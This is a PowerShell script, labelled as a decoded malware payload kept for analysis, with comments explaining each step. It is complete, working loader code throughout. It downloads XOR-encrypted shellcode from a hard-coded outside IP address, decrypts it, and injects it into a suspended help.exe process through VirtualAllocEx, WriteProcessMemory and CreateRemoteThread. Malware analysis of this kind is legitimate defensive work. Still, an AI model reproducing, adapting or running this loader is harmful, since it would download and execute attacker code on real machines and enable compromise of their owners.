# ============================================================================
# DECODED MALICIOUS POWERSHELL PAYLOAD
# ============================================================================
# WARNING: DO NOT EXECUTE THIS CODE - FOR ANALYSIS ONLY
# This is the decoded version of the hex-encoded malware payload
# ============================================================================

Add-Type -TypeDefinition @"
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
[StructLayout(LayoutKind.Sequential)]
public struct PROCESS_INFORMATION
{
    public IntPtr hP;
    public IntPtr ht;
    public uint dwProcessId;
    public uint dwThreadId;
}
[StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
public struct STARTUPINFO
{
    public uint cb;
    public string lpReserved;
    public string lpDesktop;
    public string lpTitle;
    public uint dwX;
    public uint dwY;
    public uint dwXSize;
    public uint dwYSize;
    public uint dwXCountChars;
    public uint dwYCountChars;
    public uint dwFillAttribute;
    public uint dwFlags;
    public uint wShowWindow;
    public short cbReserved2;
    public IntPtr lpReserved2;
    public IntPtr hStdInput;
    public IntPtr hStdOutput;
    public IntPtr hStdError;
}
public static class Kernel32
{
    [DllImport("kernel32.dll")]
    public static extern bool CreateProcess(string a,string b,uint c,uint d,bool e,uint f,IntPtr g,string h, ref STARTUPINFO i,out PROCESS_INFORMATION j);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GlobalAlloc(uint a,uint b);
    [DllImport("kernel32.dll")]
    public static extern IntPtr VirtualAllocEx(IntPtr a,IntPtr b, uint c,uint d, uint  e);
    [DllImport("kernel32.dll")]
    public static extern bool WriteProcessMemory(IntPtr a,IntPtr b,IntPtr c,uint  d,IntPtr e);
    [DllImport("kernel32.dll")]
    public static extern IntPtr WaitForSingleObject(IntPtr a,uint b);
    [DllImport("kernel32.dll")]
    public static extern IntPtr CreateRemoteThread(IntPtr a,IntPtr b,uint c,IntPtr d,IntPtr e,uint f,IntPtr g);
}
"@

# Download encrypted shellcode from malicious server
$webClient = New-Object System.Net.WebClient
$url = "http://45.83.140.12/pot/jack/logo.bin"

$shellbuf = $webClient.DownloadData($url)
$shellsize = $shellbuf.Length

# XOR decrypt the downloaded payload using first byte as key
for ($i = 1; $i -lt $shellsize; $i++) {
    $shellbuf[$i] = $shellbuf[$i] -bxor $shellbuf[0]
}

# Initialize structures for process creation
$si = New-Object STARTUPINFO;
$pi = New-Object PROCESS_INFORMATION;

# Allocate global memory for shellcode
$addr = [Kernel32]::GlobalAlloc(0x40, $shellsize + 100);

# Copy decrypted shellcode to allocated memory
for ($i = 1;$i -lt $shellsize;$i++){
	[System.Runtime.InteropServices.Marshal]::WriteByte($addr, $i - 1, $shellbuf[$i]);
}

# Create suspended process (help.exe) for injection
# Flag 0x04 = CREATE_SUSPENDED
[Kernel32]::CreateProcess("c:\windows\SysWOW64\help.exe",0,0,0,0,0x04,0,"c:",[ref] $si,[ref] $pi);

# Get handle to created process
$kZZZZ=$pi.hP;

# Allocate memory in target process with RWX permissions
# 0x1000 = MEM_COMMIT, 0x40 = PAGE_EXECUTE_READWRITE
$mZZZZ=[Kernel32]::VirtualAllocEx($kZZZZ,0,$shellsize + 100,0x1000,0x40);

# Write shellcode to target process memory
[Kernel32]::WriteProcessMemory($kZZZZ,$mZZZZ,$addr, $shellsize, 0);

# Create remote thread in target process to execute shellcode
$lZZZZ = [Kernel32]::CreateRemoteThread($kZZZZ, 0, 0, $mZZZZ, 0, 0, 0);

# Wait for shellcode execution (500 seconds timeout)
[Kernel32]::WaitForSingleObject($lZZZZ, 500*1000);
